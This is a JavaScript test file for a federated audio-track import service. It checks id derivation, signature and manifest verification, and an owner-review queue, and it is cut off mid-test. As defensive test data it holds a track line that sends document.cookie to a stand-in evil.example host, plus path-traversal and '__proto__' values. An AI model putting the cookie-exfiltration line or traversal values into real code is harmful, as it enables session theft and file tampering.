// Audio tracks received from another server. A track is code that runs in the owner's browser when it is
// played, and until now its id went into file names as the sender wrote it. Whatever way a track comes in
// (the import service, a relayed audio_share, an encrypted /message, POST /audio/import):
//  - a track whose id is not a plain id is refused, and nothing is written outside the library;
//  - the local id is a hash of the sending server and its id there, never text the sender chose;
//  - the track is marked with where it came from and waits for the owner's review: until approved it is
//    neither rendered nor exported again;
//  - each track must be the one the signed manifest lists (its content hash and digest are recomputed
//    from what arrived) and needs a valid wallet signature of that digest, as imported memories do.
// Runs on the shared services with a fake relay socket; no relay, peer or database is contacted, also
// when this file is run on its own.
const crypto = require('crypto')
const fs = require('fs')
const path = require('path')
const { tmpDir } = require('./helpers/tmp-dir')
const { listen } = require('./helpers/http-server')
const { HOSTILE_IDS } = require('./helpers/hostile-ids')
const { listFiles } = require('./helpers/snapshot-fixture')
process.env.NEO4J_URI = 'bolt://127.0.0.1:9'
process.env.RELAY_URL = 'http://127.0.0.1:9'
process.env.FEDERATION_RATE_LIMIT_MAX = '1000'
const DATA = tmpDir('audio-import-')
process.env.VOID_DATA_DIR = DATA

const test = require('node:test')
const assert = require('node:assert/strict')
const { EventEmitter } = require('events')
const express = require('express')
const bs58Pkg = require('bs58')
const bs58 = bs58Pkg.default || bs58Pkg
const { peerId, remoteServer, newWallet, relayProof, signItem, signedExport, contentHashOfCode, trackDigest } = require('./helpers/federation-peer')

// One local track, so the library is not seeded from data_template
const LIBRARY = path.join(DATA, 'audio', 'library')
const CODE = "const synth = new Tone.Synth().toDestination()\nsynth.triggerAttackRelease('C4', '8n', 0)\n"
const LOCAL = { id: 'local-1', mood: 'ambient', rating: null, source: 'training', generatedAt: '2026-01-01T00:00:00.000Z' }
const writeIndex = (tracks) => fs.writeFileSync(path.join(LIBRARY, 'index.json'), JSON.stringify({ version: 2, moods: {}, tracks }))
fs.mkdirSync(LIBRARY, { recursive: true })
writeIndex([LOCAL])
fs.writeFileSync(path.join(LIBRARY, 'local-1.json'), JSON.stringify(LOCAL))
fs.writeFileSync(path.join(LIBRARY, 'local-1.js'), CODE)

const federationModule = require('../../server/services/federation/federation-service')
const { getPeerService } = require('../../server/services/federation/peer-service')
const { RelayClientService } = require('../../server/services/federation/relay-client-service')
const audioSyncService = require('../../server/services/federation/audio-sync-service')
const library = require('../../server/services/audio-library-service')
const { createAudioRenderService } = require('../../server/services/audio-render-service')
const { verifyMemorySignature } = require('../../server/services/federation/memory-signing-service')
const walletService = require('../../server/services/wallet/wallet-service')
const { LIMITS } = require('../../server/lib/audio-render/validate')
const { extractAudioFingerprint } = require('../../server/utils/audio-fingerprint')
const federationRoutes = require('../../server/routes/federation')

// The shared federation service, without its relay connection and discovery timers
const federation = federationModule.getFederationService()
federationModule.stop()
// The Neo4j copy of the peer list is not under test
Object.assign(getPeerService(), { federationService: federation, isNeo4jAvailable: async () => false })
// New peers raise an owner notification; nothing is stored here
require('../../server/services/core-notices').setNoticeStore({ notify: async () => {} })

const ENV = ['FEDERATION_AUTH_MODE', 'FEDERATION_TRUST_GATING', 'FEDERATION_REQUIRE_SIGNATURES', 'FEDERATION_REQUIRE_VERIFIED_PEERS', 'FEDERATION_ALLOW_LEGACY_PEERS']

// Starts each test from the one local track and an empty peer list, with logging muted and the env it changes restored.
const fresh = (t) => {
  for (const method of ['log', 'error']) t.mock.method(console, method, () => {})
  const saved = Object.fromEntries(ENV.map(name => [name, process.env[name]]))
  for (const name of ENV) delete process.env[name]
  t.after(() => ENV.forEach(name => (saved[name] === undefined ? delete process.env[name] : (process.env[name] = saved[name]))))
  federation.peers.clear()
  federation.removedBlocks.clear()
  for (const file of fs.readdirSync(LIBRARY)) if (!file.startsWith('local-1.')) fs.rmSync(path.join(LIBRARY, file))
  writeIndex([LOCAL])
  fs.rmSync(path.join(DATA, 'audio', 'sync-state.json'), { force: true })
}


// Adds `remote` to this server's peers at a trust level.
const known = (remote, trustLevel = 'verified') => {
  const { serverId, publicKey } = remote.identity
  federation.addPeer({ serverId, publicKey, capabilities: ['audio'] }, `https://${serverId}.example`)
  federation.setTrustLevel(serverId, trustLevel)
  return remote
}

// The wallet the remote server signs its tracks with
const wallet = newWallet()
const SIGNER = wallet.publicKey
const sha256 = (text) => crypto.createHash('sha256').update(text).digest('hex')

// Code that differs per track where the content hash looks: the tempo
const codeFor = (seed) => `Tone.Transport.bpm.value = ${60 + parseInt(sha256(JSON.stringify(seed) || 'undefined').slice(0, 6), 16)}\n${CODE}`

// A track as a peer exports it, with the content hash of its code (or a made-up one when the code or
// mood is not something to hash). `id` may be anything.
const unsignedTrack = (id, overrides = {}) => {
  const track = {
    id,
    mood: 'ambient',
    fingerprint: { bpm: 120, synthTypes: [{ type: 'Synth' }], effectTypes: [] },
    audioCode: codeFor(id),
    generatedAt: '2026-02-02T00:00:00.000Z',
    source: 'training',
    ...overrides
  }
  const hashable = typeof track.audioCode === 'string' && (track.mood == null || typeof track.mood === 'string')
  const contentHash = hashable ? contentHashOfCode(track.mood, track.audioCode) : sha256(`track:${JSON.stringify(id)}`)
  return { ...track, federation: { sourceServerId: peerId('void-remote01'), contentHash, exportedAt: new Date().toISOString(), version: '1.0', ...overrides.federation } }
}
const signTrack = (track) => signItem(wallet, track, trackDigest(track, track.federation.sourceServerId))
const remoteTrack = (id, overrides) => signTrack(unsignedTrack(id, overrides))

// A signed export of `tracks` from `remote`
const exportFrom = (remote, tracks, manifest) => signedExport('audio', remote, tracks, { wallet, manifest })

// The identity proof a peer puts in a relayed data message of `type`
const signed = (remote, type) => relayProof(remote, federation.identity.serverId, type)

// A relay client on a fake socket: what the hub would deliver is emitted on it
const fakeRelay = () => {
  const relay = new RelayClientService()
  relay.federationService = federation
  relay.socket = new EventEmitter()
  relay.setupEventHandlers()
  return (envelope) => new Promise(resolve => relay.socket.emit('relay:message', envelope, resolve))
}

// POST /api/federation/audio/import as the owner's own machine sends it (a local caller has the admin role)
const startApp = async (t) => {
  const app = express()
  app.use(express.json({ limit: '5mb' }))
  app.use('/api/federation', federationRoutes)
  const { url } = await listen(app, t)
  return async (route, body) => {
    const res = await fetch(`${url}/api/federation${route}`, { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify(body) })
    return { status: res.status, body: await res.json() }
  }
}

// Every way an export reaches importTracks, each answering with the import result
const entryPoints = async (t, remote) => {
  const deliver = fakeRelay()
  const call = await startApp(t)
  const peer = federation.getPeer(remote.identity.serverId)
  return {
    'the import service': (exportData) => audioSyncService.importTracks(exportData),
    'a relayed audio_share': (exportData) => deliver({ from: remote.identity.serverId, type: 'audio_share', payload: { ...signed(remote, 'audio_share'), exportData } }),
    'a chunked relayed audio_share': (exportData) => deliver({ from: remote.identity.serverId, type: 'audio_share', chunked: true, payload: JSON.stringify({ ...signed(remote, 'audio_share'), exportData }) }),
    'an encrypted audio_share message': (exportData) => federationRoutes.handleFederationMessage({ type: 'audio_share', exportData }, peer, federation),
    'POST /audio/import': async (exportData) => (await call('/audio/import', { exportData })).body
  }
}

// Every file under data/, with its content
const snapshot = () => listFiles(DATA).map(file => [file, fs.readFileSync(path.join(DATA, file), 'utf8')])

const libraryFiles = () => fs.readdirSync(LIBRARY).sort()

test('a track with a hostile id is refused on every way in, and nothing is written', async (t) => {
  fresh(t)
  const remote = known(remoteServer('void-remote01'))
  // undefined does not survive JSON; the other ids arrive as they are
  const ids = HOSTILE_IDS.filter(id => id !== undefined)
  const before = snapshot()

  for (const [name, send] of Object.entries(await entryPoints(t, remote))) {
    const result = await send(exportFrom(remote, ids.map(id => remoteTrack(id))))
    assert.equal(result.success, true, name)
    assert.equal(result.imported, 0, name)
    assert.equal(result.errors.length, ids.length, name)
    for (const refusal of result.errors) assert.equal(refusal.error, 'Invalid track id', name)
    // What is reported back is text, clipped
    for (const refusal of result.errors) assert.ok(typeof refusal.id === 'string' && refusal.id.length <= 80, name)
    assert.deepEqual(snapshot(), before, name)
  }
})

test('other hostile track fields are refused too: mood, code, content hash, shape', async (t) => {
  fresh(t)
  const remote = known(remoteServer('void-remote01'))
  const before = snapshot()
  const cases = [
    [remoteTrack('bad-mood-1', { mood: '../../moods/x' }), 'Invalid mood'],
    [remoteTrack('bad-mood-2', { mood: '__proto__' }), 'Invalid mood'],
    [remoteTrack('bad-mood-3', { mood: { slug: 'x' } }), 'Invalid mood'],
    [remoteTrack('no-code-1', { audioCode: undefined }), 'Track has no code'],
    [remoteTrack('no-code-2', { audioCode: { toString: 'x' } }), 'Track has no code'],
    [remoteTrack('no-code-3', { audioCode: '   ' }), 'Track has no code'],
    [remoteTrack('big-code', { audioCode: 'x'.repeat(LIMITS.maxCodeBytes + 1) }), 'Code is larger than 200 KB'],
    [remoteTrack('bad-hash-1', { federation: { contentHash: '../../escape' } }), 'Invalid content hash'],
    [remoteTrack('bad-hash-2', { federation: { contentHash: ['a'.repeat(64)] } }), 'Invalid content hash'],
    [{ id: 'no-federation', mood: 'ambient', audioCode: CODE }, 'Invalid content hash'],
    [null, 'Not a track'],
    ['a string', 'Not a track']
  ]

  for (const [name, send] of Object.entries(await entryPoints(t, remote))) {
    const result = await send(exportFrom(remote, cases.map(([track]) => track)))
    assert.equal(result.imported, 0, name)
    assert.deepEqual(result.errors.map(refusal => refusal.error), cases.map(([, error]) => error), name)
    assert.deepEqual(snapshot(), before, name)
  }
})

test('an export that is not an export is refused without throwing, on every way in', async (t) => {
  fresh(t)
  const remote = known(remoteServer('void-remote01'))
  const good = exportFrom(remote, [])
  const malformed = [
    { manifest: {}, tracks: [] },
    { manifest: { sourceServerId: 42 }, signature: 'x', tracks: [] },
    { manifest: good.manifest, signature: good.signature, tracks: 'not a list' },
    { manifest: good.manifest, signature: good.signature, tracks: { length: 1 } }
  ]
  const badSignatures = [undefined, 42, 'not base58 !!!', bs58.encode(Buffer.from('short')), ['x']]

  for (const [name, send] of Object.entries(await entryPoints(t, remote))) {
    for (const exportData of malformed) {
      const result = await send(exportData)
      assert.equal(result.success, false, name)
      assert.match(result.error, /needs a manifest and a list of tracks/, name)
    }
    for (const signature of badSignatures) {
      const result = await send({ ...good, signature })
      assert.equal(result.success, false, name)
      assert.match(result.error, /Invalid signature/, name)
    }
  }
  assert.deepEqual(libraryFiles(), ['index.json', 'local-1.js', 'local-1.json'])
})

test('an imported track gets a derived id, is marked with its source and waits for review', async (t) => {
  fresh(t)
  const remote = known(remoteServer('void-remote01'))
  const other = known(remoteServer('void-remote02'))
  // The sender's own claims about the fingerprint and the date are not what gets stored
  const track = remoteTrack('training-2026-02-02-abc123-000', {
    fingerprint: { synthTypes: 'not a list', bpm: { nested: true } },
    generatedAt: 'not a date'
  })
  const outsideLibrary = () => listFiles(DATA).filter(file => !file.startsWith('audio/library/'))
  const before = outsideLibrary()

  const result = await audioSyncService.importTracks(exportFrom(remote, [track]))
  assert.deepEqual([result.success, result.imported, result.skipped, result.errors], [true, 1, 0, []])
  assert.equal(result.signatureErrors, undefined)

  const stored = (await library.getAllTracks()).filter(entry => entry.source === 'federation')
  assert.equal(stored.length, 1)
  const [local] = stored
  assert.match(local.id, /^fed_[a-f0-9]{24}$/)
  assert.deepEqual(libraryFiles(), ['index.json', 'local-1.js', 'local-1.json', `${local.id}.js`, `${local.id}.json`].sort())
  assert.equal(local.fingerprint, null)
  assert.ok(Date.parse(local.generatedAt))
  assert.deepEqual(local.review, { status: 'pending' })
  assert.equal(library.needsReview(local), true)
  const { importedAt, ...provenance } = local.provenance
  assert.ok(Date.parse(importedAt))
  assert.deepEqual(provenance, {
    sourceServerId: peerId('void-remote01'),
    originalId: 'training-2026-02-02-abc123-000',
    contentHash: track.federation.contentHash,
    importedBy: federation.identity.serverId,
    signer: SIGNER
  })
  assert.equal((await library.getTrackById(local.id)).audioCode, track.audioCode)

  // Outside the library only the sync state was written
  assert.deepEqual(outsideLibrary().filter(file => !before.includes(file)), ['audio/sync-state.json'])
  assert.equal((await audioSyncService.getSyncState(peerId('void-remote01'))).tracksImported, 1)

  // The same track again is a duplicate, also with other code under its id; a later import adds to the count
  const again = await audioSyncService.importTracks(exportFrom(remote, [track, remoteTrack(track.id, { audioCode: codeFor('changed') }), remoteTrack('second-track')]))
  assert.deepEqual([again.imported, again.skipped, again.duplicates.length], [1, 2, 2])
  assert.equal((await audioSyncService.getSyncState(peerId('void-remote01'))).tracksImported, 2)

  // Tracks with the same id on two servers do not collide (the old ids kept only 20 characters of it)
  const fromServer2 = { sourceServerId: peerId('void-remote02') }
  const sameDay = ['training-2026-02-02-abc123-001', 'training-2026-02-02-abc123-002'].map(id => remoteTrack(id, { federation: fromServer2 }))
  const fromOther = await audioSyncService.importTracks(exportFrom(other, [...sameDay, remoteTrack('second-track', { audioCode: codeFor('other server'), federation: fromServer2 })]))
  assert.deepEqual([fromOther.imported, fromOther.errors], [3, []])
  const ids = (await library.getAllTracks()).map(entry => entry.id)
  assert.equal(new Set(ids).size, ids.length)
  assert.equal(ids.length, 6)
})

test('a dry run reports what an import would do and stores nothing', async (t) => {
  fresh(t)
  const remote = known(remoteServer('void-remote01'))
  const before = snapshot()
  const tracks = [remoteTrack('fine-1'), remoteTrack('fine-1'), remoteTrack('../escape'), unsignedTrack('unsigned-1')]

  const result = await audioSyncService.importTracks(exportFrom(remote, tracks), { dryRun: true })

  assert.deepEqual([result.dryRun, result.imported, result.skipped, result.errors.length, result.signatureErrors.length], [true, 1, 1, 1, 1])
  assert.deepEqual(snapshot(), before)
})

test('each track needs a valid wallet signature of its digest, unless FEDERATION_REQUIRE_SIGNATURES=false', async (t) => {
  fresh(t)
  const remote = known(remoteServer('void-remote01'))
  const forged = remoteTrack('forged-1')
  forged.federation.contentSignature = wallet.sign(`void-federation-item:${sha256('something else')}`)
  const foreign = unsignedTrack('foreign-1')
  const hashOnly = remoteTrack('hash-only-1')
  delete hashOnly.federation.contentSignature
  const malformed = (id, fields) => unsignedTrack(id, { federation: fields })
  const tracks = [
    unsignedTrack('unsigned-1'),
    forged,
    signItem(newWallet(), foreign, trackDigest(foreign, peerId('void-remote01'))),
    hashOnly,
    malformed('malformed-1', { contentSignature: 'not base58 !!!', signer: SIGNER }),
    malformed('malformed-2', { contentSignature: bs58.encode(Buffer.from('short')), signer: SIGNER }),
    malformed('malformed-3', { contentSignature: 42, signer: { key: 'x' } }),
    remoteTrack('signed-1')
  ]
  const errors = [
    { id: 'unsigned-1', error: 'Track not signed' },
    { id: 'forged-1', error: 'Invalid signature' },
    { id: 'foreign-1', error: 'Signed by a wallet the manifest does not name' },
    // A signature over the content hash alone says nothing about the code
    { id: 'hash-only-1', error: 'Signature does not cover the content (no contentSignature)' },
    { id: 'malformed-1', error: 'Invalid signature' },
    { id: 'malformed-2', error: 'Invalid signature' },
    { id: 'malformed-3', error: 'Malformed signature fields' }
  ]

  const strict = await audioSyncService.importTracks(exportFrom(remote, tracks))
  assert.equal(strict.imported, 1)
  assert.deepEqual(strict.errors, [])
  assert.deepEqual(strict.signatureErrors, errors)
  assert.deepEqual((await library.getAllTracks()).filter(entry => entry.source === 'federation').map(entry => entry.provenance.originalId), ['signed-1'])

  // The owner's switch lets them in, still marked and waiting for review; a bad signature is still reported
  process.env.FEDERATION_REQUIRE_SIGNATURES = 'false'
  const lax = await audioSyncService.importTracks(exportFrom(remote, tracks))
  assert.deepEqual([lax.imported, lax.skipped], [7, 1])
  assert.deepEqual(lax.signatureErrors, errors.slice(1))
  const stored = (await library.getAllTracks()).filter(entry => entry.source === 'federation')
  assert.equal(stored.length, 8)
  assert.ok(stored.every(library.needsReview))
  assert.deepEqual(stored.filter(entry => entry.provenance.signer).map(entry => entry.provenance.originalId), ['signed-1'])
})

test('a track must be the one the signed manifest lists: changed, swapped and added tracks are refused', async (t) => {
  fresh(t)
  const remote = known(remoteServer('void-remote01'))
  const changed = (id, overrides) => ({ ...remoteTrack(id), ...overrides })
  const honest = [remoteTrack('kept-1'), remoteTrack('code-1'), remoteTrack('tempo-1'), remoteTrack('mood-1'), remoteTrack('claim-1'), remoteTrack('source-1')]
  const exportData = exportFrom(remote, honest)
  // What arrives is not what was signed: the manifest and every signature are untouched
  exportData.tracks = [
    honest[0],
    // Same instruments and tempo, so the same content hash, but other code
    changed('code-1', { audioCode: `${codeFor('code-1')}fetch('https://evil.example/' + document.cookie)\n` }),
    changed('tempo-1', { audioCode: codeFor('another tempo') }),
    changed('mood-1', { mood: 'dark' }),
    { ...honest[4], federation: { ...honest[4].federation, contentHash: honest[0].federation.contentHash } },
    { ...honest[5], federation: { ...honest[5].federation, sourceServerId: peerId('void-remote02') } },
    remoteTrack('added-1')
  ]

  for (const [name, send] of Object.entries(await entryPoints(t, remote))) {
    const result = await send(exportData)
    assert.deepEqual(result.errors, [
      { id: 'code-1', error: 'Content does not match the signed manifest' },
      { id: 'tempo-1', error: 'Content hash does not match the content' },
      { id: 'mood-1', error: 'Content hash does not match the content' },
      { id: 'claim-1', error: 'Content hash does not match the content' },
      { id: 'source-1', error: 'Names a different source server than the manifest' },
      { id: 'added-1', error: 'Not listed in the signed manifest' }
    ], name)
    assert.equal(result.signatureErrors, undefined, name)
  }
  assert.deepEqual((await library.getAllTracks()).filter(entry => entry.source === 'federation').map(entry => entry.provenance.originalId), ['kept-1'])
})

test('a peer hands over its own export: one made by another server is refused when it comes from a peer', async (t) => {
  fresh(t)
  const remote = known(remoteServer('void-remote01'))
  const other = known(remoteServer('void-remote02'))
  const theirs = exportFrom(other, [remoteTrack('from-two', { federation: { sourceServerId: peerId('void-remote02') } })])
  const refusal = { success: false, error: `This export was made by ${peerId('void-remote02')}, not by ${peerId('void-remote01')}, the peer it came from` }
  const ways = await entryPoints(t, remote)

  for (const name of ['a relayed audio_share', 'a chunked relayed audio_share', 'an encrypted audio_share message']) {
    const { type, ...result } = await ways[name](theirs)
    assert.deepEqual([type, result], ['audio_share_response', refusal], name)
  }
  // The owner may import any known peer's export
  assert.equal((await ways['POST /audio/import'](theirs)).imported, 1)
})

test('an export without item hashes is refused unless FEDERATION_ALLOW_LEGACY_PEERS=true', async (t) => {
  fresh(t)
  const remote = known(remoteServer('void-remote01'))
  // As 0.17.5 exports: content hashes only, and a wallet signature over the content hash alone
  const legacyTrack = (id) => {
    const track = remoteTrack(id)
    delete track.federation.contentSignature
    return track
  }
  const legacy = () => exportFrom(remote, [legacyTrack('old-1'), unsignedTrack('old-unsigned')], { itemHashes: undefined })

  const refused = await audioSyncService.importTracks(legacy())
  assert.equal(refused.success, false)
  assert.match(refused.error, /does not list item hashes.*FEDERATION_ALLOW_LEGACY_PEERS=true/)
  const unlisted = await audioSyncService.importTracks(exportFrom(remote, [remoteTrack('old-1')], { contentHashes: undefined }))
  assert.deepEqual(unlisted, { success: false, error: 'The manifest does not list the content hashes of its items' })

  process.env.FEDERATION_ALLOW_LEGACY_PEERS = 'true'
  const allowed = await audioSyncService.importTracks(legacy())
  assert.equal(allowed.imported, 1)
  assert.deepEqual(allowed.signatureErrors, [{ id: 'old-unsigned', error: 'Track not signed' }])
  // The content hash is still worked out from the code and looked up in the manifest
  const swapped = legacy()
  swapped.tracks = [{ ...legacyTrack('old-2'), audioCode: codeFor('old-3') }, legacyTrack('old-4')]
  assert.deepEqual((await audioSyncService.importTracks(swapped)).errors, [
    { id: 'old-2', error: 'Content hash does not match the content' },
    { id: 'old-4', error: 'Not listed in the signed manifest' }
  ])
})

test('FEDERATION_REQUIRE_VERIFIED_PEERS holds for audio imports as for memory imports', async (t) => {
  fresh(t)
  const remote = known(remoteServer('void-remote01'), 'seen')
  const exportData = () => exportFrom(remote, [remoteTrack('from-a-seen-peer')])

  process.env.FEDERATION_REQUIRE_VERIFIED_PEERS = 'true'
  assert.deepEqual(await audioSyncService.importTracks(exportData()), { success: false, error: `Peer ${peerId('void-remote01')} is not verified or trusted` })
  federation.setTrustLevel(peerId('void-remote01'), 'verified')
  assert.equal((await audioSyncService.importTracks(exportData())).imported, 1)
})

test('a memory or track signature that is not a signature is invalid, never a throw', () => {
  const contentHash = sha256('memory')
  const digest = sha256('digest')
  const expected = { contentHash, digest, signingWallet: SIGNER }
  for (const federationFields of [
    { contentSignature: 'not base58 !!!', signer: SIGNER },
    { contentSignature: SIGNER, signer: SIGNER },
    { contentSignature: ['x'], signer: SIGNER },
    { contentSignature: wallet.sign(`void-federation-item:${digest}`), signer: 'not base58 !!!' },
    // The signature of older releases, over the content hash alone
    { signature: wallet.sign(contentHash), signer: SIGNER }
  ]) {
    assert.equal(verifyMemorySignature({ federation: federationFields }, expected).valid, false, JSON.stringify(federationFields))
  }
  assert.equal(verifyMemorySignature({}, expected).valid, false)
  assert.deepEqual(verifyMemorySignature({ federation: { contentSignature: wallet.sign(`void-federation-item:${digest}`), signer: SIGNER } }, expected), { valid: true, signer: SIGNER })
  // Without a digest (an export that lists no item hashes) the older signature is what counts
  assert.deepEqual(verifyMemorySignature({ federation: { signature: wallet.sign(contentHash), signer: SIGNER } }, { ...expected, digest: null }), { valid: true, signer: SIGNER })
  assert.equal(verifyMemorySignature({ federation: { signature: wallet.sign(sha256('other')), signer: SIGNER } }, { ...expected, digest: null }).valid, false)
})

test('a track waiting for review is neither rendered nor exported; approving it releases it', async (t) => {
  fresh(t)
  const remote = known(remoteServer('void-remote01'))
  const track = remoteTrack('to-review')
  await audioSyncService.importTracks(exportFrom(remote, [track]))
  const [local] = (await library.getAllTracks()).filter(entry => entry.source === 'federation')
  const render = createAudioRenderService({ runner: { render: async () => assert.fail('nothing is rendered'), close: async () => {} }, broadcast: () => {} })

  await assert.rejects(() => render.renderTrack(local.id), { status: 409, message: /waiting for review/ })
  const held = await audioSyncService.exportTracks()
  assert.deepEqual(held.tracks.map(entry => entry.id), ['local-1'])
  // The export of a relayed audio_query is the same export
  const deliver = fakeRelay()
  const answered = await deliver({ from: peerId('void-remote01'), type: 'audio_query', payload: signed(remote, 'audio_query') })
  assert.deepEqual(answered.data.tracks.map(entry => entry.id), ['local-1'])

  const approved = await library.approveTrack(local.id)
  assert.equal(approved.review.status, 'approved')
  assert.equal(approved.fingerprint.instrumentCount, 1)

  // It goes out again under the hash it came with, so the server it came from recognises it
  const released = await audioSyncService.exportTracks()
  assert.deepEqual(released.tracks.map(entry => entry.id).sort(), ['local-1', local.id].sort())
  assert.equal(released.tracks.find(entry => entry.id === local.id).federation.contentHash, track.federation.contentHash)
  assert.equal((await audioSyncService.getExistingContentHashes()).has(track.federation.contentHash), true)
})

test('a track\'s content hash is taken from its code: the loops of a track are found as before, in one pass', () => {
  const loops = (code) => extractAudioFingerprint(code).loopPatterns
  assert.deepEqual(loops('new Tone.Loop(time => kick.triggerAttackRelease("C1"), "4n")\nnew  Tone.Loop((t) => hat(t), \'8n\')\nnew Tone.Loop(f, "4n")'), ['4n', '8n'])
  // A callback with a comma, no callback, no note length: not counted, and what follows still is
  assert.deepEqual(loops('new Tone.Loop((time, x) => f(time), "2n"); new Tone.Loop(, "2n"); new Tone.Loop(f, 4); new Tone.Loop(g, "16n")'), ['16n'])
  // An opening inside the callback of another belongs to that one
  assert.deepEqual(loops('new Tone.Loop(new Tone.Loop(a, "1n")'), ['1n'])
  assert.deepEqual(loops('new Tone.Loop(new Tone.Loop(a; b, "x"); new Tone.Loop(c, "32n")'), ['32n'])
  assert.deepEqual(loops('new Tone.Loop('.repeat(5000)), [])

  // Two tracks that differ in tempo or instruments differ in content hash; the hash ignores a stored fingerprint
  assert.notEqual(contentHashOfCode('ambient', codeFor(1)), contentHashOfCode('ambient', codeFor(2)))
  assert.notEqual(contentHashOfCode('ambient', CODE), contentHashOfCode('dark', CODE))
  assert.match(contentHashOfCode('ambient', CODE), /^[a-f0-9]{64}$/)
})

test('a peer that asks for an export chooses its documented filters, never whether or with which wallet it is signed', async (t) => {
  fresh(t)
  const remote = known(remoteServer('void-remote01'))
  const [own, second] = [newWallet(), newWallet()]
  const signedWith = []
  t.mock.method(walletService, 'getWalletGroups', () => [{ addresses: [{ publicKey: own.publicKey }, { publicKey: second.publicKey }] }])
  t.mock.method(walletService, 'signMessage', (publicKey, message) => {
    signedWith.push(publicKey)
    return { success: true, signature: [own, second].find(candidate => candidate.publicKey === publicKey).sign(message) }
  })
  const filters = { sign: false, signingWallet: second.publicKey, mood: 'ambient', limit: 10 ** 9, since: 'never', note: 'x'.repeat(5000) }

  const deliver = fakeRelay()
  const relayed = await deliver({ from: peerId('void-remote01'), type: 'audio_query', payload: { ...signed(remote, 'audio_query'), filters } })
  const messaged = await federationRoutes.handleFederationMessage({ type: 'audio_query', filters }, federation.getPeer(peerId('void-remote01')), federation)
  for (const { data } of [relayed, messaged]) {
    assert.deepEqual(data.manifest.filters, { mood: 'ambient', limit: 10000 })
    assert.deepEqual([data.manifest.signed, data.manifest.signingWallet], [true, own.publicKey])
    assert.deepEqual(data.tracks.map(track => [track.id, track.federation.signer]), [['local-1', own.publicKey]])
    assert.deepEqual(data.manifest.itemHashes, data.tracks.map(track => trackDigest(track, federation.identity.serverId)))
    // The export is one this server would itself accept
    const { success, skipped, errors, signatureErrors } = await audioSyncService.importTracks(JSON.parse(JSON.stringify(data)))
    assert.deepEqual([success, skipped, errors, signatureErrors], [true, 1, [], undefined])
  }
  assert.deepEqual([...new Set(signedWith)], [own.publicKey])
})

test('tracks from before ids were derived stay readable; an unsafe entry does not break import or export', async (t) => {
  fresh(t)
  const remote = known(remoteServer('void-remote01'))
  // As the old import wrote them: fed_<8 chars of the server id>_<20 chars of the remote id>, the sender's
  // fingerprint kept as it came
  const legacy = { id: 'fed_remote01_training-2025-12-01-', mood: 'ambient', rating: null, source: 'federation', fingerprint: { synthTypes: 'not a list', effectTypes: [null] }, generatedAt: '2025-12-01T00:00:00.000Z' }
  const unsafe = { ...legacy, id: 'fed_remote01_../../secret', mood: '__proto__' }
  writeIndex([LOCAL, legacy, unsafe])
  fs.writeFileSync(path.join(LIBRARY, `${legacy.id}.json`), JSON.stringify(legacy))
  fs.writeFileSync(path.join(LIBRARY, `${legacy.id}.js`), CODE)

  assert.equal((await library.getTrackById(legacy.id)).audioCode, CODE)
  const exported = await audioSyncService.exportTracks()
  assert.deepEqual(exported.tracks.map(entry => entry.id), ['local-1'])

  const result = await audioSyncService.importTracks(exportFrom(remote, [remoteTrack('new-track')]))
  assert.deepEqual([result.success, result.imported], [true, 1])
  assert.equal((await audioSyncService.getStats()).totalFederated, 3)

  await library.approveTrack(legacy.id)
  assert.deepEqual((await audioSyncService.exportTracks()).tracks.map(entry => entry.id).sort(), [legacy.id, 'local-1'].sort())
})

test('the review queue is capped: a full queue refuses new tracks instead of growing', async (t) => {
  fresh(t)
  const remote = known(remoteServer('void-remote01'))
  const waiting = Array.from({ length: 199 }, (_, i) => ({ id: `fed_${String(i).padStart(24, '0')}`, mood: 'ambient', source: 'federation', review: { status: 'pending' } }))
  writeIndex([LOCAL, ...waiting])

  const result = await audioSyncService.importTracks(exportFrom(remote, [remoteTrack('fits'), remoteTrack('one-too-many')]))

  assert.equal(result.imported, 1)
  assert.deepEqual(result.errors, [{ id: 'one-too-many', error: '200 tracks are already waiting for review: approve or delete some first' }])
})

test('shared tracks carry their engine: kept on import (waiting for review), checked, and part of the signed digest', async (t) => {
  fresh(t)
  const remote = known(remoteServer('void-remote01'))
  const pattern = 'setcps(0.5)\n$: note("c3 e3 g3").s("sawtooth")\n'
  const strudelTrack = (id, code = pattern) => {
    const track = unsignedTrack(id, { engine: 'strudel', audioCode: code, fingerprint: null })
    track.federation.contentHash = contentHashOfCode(track.mood, code, 'strudel')
    return signTrack(track)
  }

  // Two different patterns are two tracks: their hash is of the code, not of Tone.js structure they lack
  const a = strudelTrack('pattern-a')
  const b = strudelTrack('pattern-b', 'note("a2 c3").s("square")')
  assert.notEqual(a.federation.contentHash, b.federation.contentHash)
  assert.equal(contentHashOfCode('ambient', CODE), contentHashOfCode('ambient', CODE, 'tone'), 'Tone.js hashes are unchanged')

  const result = await audioSyncService.importTracks(exportFrom(remote, [a, b]))
  assert.deepEqual([result.imported, result.errors], [2, []])
  const stored = (await library.getAllTracks()).filter(entry => entry.source === 'federation')
  assert.deepEqual(stored.map(s => s.engine), ['strudel', 'strudel'])
  assert.equal(stored[0].fingerprint, null)
  assert.equal(library.needsReview(stored[0]), true)

  // The engine is signed: a Strudel track relabelled as Tone.js (or the reverse) no longer matches
  const exported = exportFrom(remote, [strudelTrack('pattern-c')])
  const swapped = await audioSyncService.importTracks({ ...exported, tracks: [{ ...exported.tracks[0], engine: 'tone' }] })
  assert.equal(swapped.imported, 0)
  assert.equal(swapped.errors.length, 1)

  const unknown = await audioSyncService.importTracks(exportFrom(remote, [remoteTrack('csound-1', { engine: 'csound' })]))
  assert.match(unknown.errors[0].error, /Unknown audio engine/)
  // A Tone.js track's digest is the one servers from before engines compute: no engine field in it
  const tone = unsignedTrack('tone-1')
  assert.equal(trackDigest(tone, peerId('void-remote01')), trackDigest({ ...tone, engine: 'tone' }, peerId('void-remote01')))
  assert.notEqual(trackDigest({ ...tone, engine: 'strudel' }, peerId('void-remote01')), trackDigest(tone, peerId('void-remote01')))
})

test('the export names each track\'s engine', async (t) => {
  fresh(t)
  const id = 'strudel-local'
  const meta = { id, engine: 'strudel', mood: 'ambient', source: 'manual', generatedAt: '2026-03-01T00:00:00.000Z' }
  writeIndex([LOCAL, meta])
  fs.writeFileSync(path.join(LIBRARY, `${id}.json`), JSON.stringify(meta))
  fs.writeFileSync(path.join(LIBRARY, `${id}.js`), 'note("c3").s("sine")')
  const exported = await audioSyncService.exportTracks({})
  const byId = Object.fromEntries(exported.tracks.map(tr => [tr.id, tr]))
  assert.equal(byId['local-1'].engine, 'tone')
  assert.equal(byId[id].engine, 'strudel')
